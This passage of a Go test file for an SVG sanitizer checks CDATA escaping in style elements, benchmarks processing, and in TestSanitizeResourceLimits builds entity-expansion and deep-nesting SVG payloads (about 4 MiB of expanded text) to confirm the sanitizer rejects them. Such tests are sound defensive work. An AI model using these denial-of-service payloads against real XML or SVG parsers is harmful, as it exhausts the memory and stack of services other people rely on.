			in:       `<style><![CDATA[<!-- a{} -->]]></style>`,
			expected: `<style>&lt;!-- a{} --&gt;</style>`,
		},
		{
			name:     "style with markup in CDATA",
			in:       `<style><![CDATA[g > a { content: "</style>&" }]]></style>`,
			expected: `<style>g &gt; a { content: "&lt;/style&gt;&amp;" }</style>`,
		},
		{
			name:     "not a style",
			in:       `<text><![CDATA[a > b]]></text>`,
			expected: `<text>a &gt; b</text>`,
		},
	}

	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	wrap := func(content string) imagedata.ImageData {
		return imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(
			`<?xml version="1.0"?><svg><!-- x -->`+content+`</svg>`,
		))
	}

	for _, tt := range tests {
		s.Run(tt.name, func() {
			in := wrap(tt.in)
			defer in.Close()

			actual, err := svgProc.Process(options.New(), in)
			s.Require().NoError(err)
			defer actual.Close()

			expected := wrap(tt.expected)
			defer expected.Close()

			s.compare(expected, actual)
		})
	}
}

// TestSanitizeResourceLimits checks that the sanitizer rejects SVGs that would
// exhaust memory (entity expansion) or stack (deep nesting) when parsed.
func (s *SvgTestSuite) TestSanitizeResourceLimits() {
	withEntity := func(value, body string) string {
		return `<!DOCTYPE svg [<!ENTITY p "` + value + `">]>` +
			`<svg xmlns="http://www.w3.org/2000/svg">` + body + `</svg>`
	}

	text := strings.Repeat("A", 4096)

	tests := []struct {
		name string
		in   string
	}{
		// 4 MiB of text
		{"expansion in a text", withEntity(text, strings.Repeat("&p;", 1024))},
		// 4 MiB spread over many attribute values
		{"expansion in attributes", withEntity(text, strings.Repeat(`<g id="`+strings.Repeat("&p;", 16)+`"/>`, 64))},
		// 4096 nested elements
		{"nesting", withEntity(strings.Repeat("<g>", 64), "<g>"+strings.Repeat("&p;", 64)+"</g>")},
	}

	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	for _, tt := range tests {
		s.Run(tt.name, func() {
			in := imagedata.NewFromBytesWithFormat(imagetype.SVG, []byte(tt.in))
			defer in.Close()

			out, err := svgProc.Process(options.New(), in)
			if out != nil {
				out.Close()
			}
			s.Require().ErrorAs(err, new(svg.SanitizeError))
		})
	}
}

func TestSvg(t *testing.T) {
	suite.Run(t, new(SvgTestSuite))
}

func BenchmarkSvgProcessing(b *testing.B) {
	testImagesPath, err := filepath.Abs("../../testdata/test-images/svg-test-suite")
	if err != nil {
		b.Fatal(err)
	}

	samples := []imagedata.ImageData{}

	defer func() {
		for _, sample := range samples {
			sample.Close()
		}
	}()

	err = filepath.Walk(testImagesPath, func(path string, info os.FileInfo, err error) error {
		if err != nil {
			b.Fatal(err)
		}

		// Skip directories
		if info.IsDir() {
			return nil
		}

		// Skip non-SVG files
		if filepath.Ext(path) != ".svg" {
			return nil
		}

		// Read SVG file
		data, err := os.ReadFile(path)
		if err != nil {
			b.Fatal(err)
		}

		samples = append(samples, imagedata.NewFromBytesWithFormat(imagetype.SVG, data))
		return nil
	})

	if err != nil {
		b.Fatal(err)
	}

	config := svg.NewDefaultConfig()
	svgProc := svg.New(&config)

	opts := options.New()

	b.ResetTimer()

	for b.Loop() {
		for _, sample := range samples {
			out, err := svgProc.Process(opts, sample)
			if err != nil {
				b.Fatal(err)
			}

			out.Close()
		}
	}
}
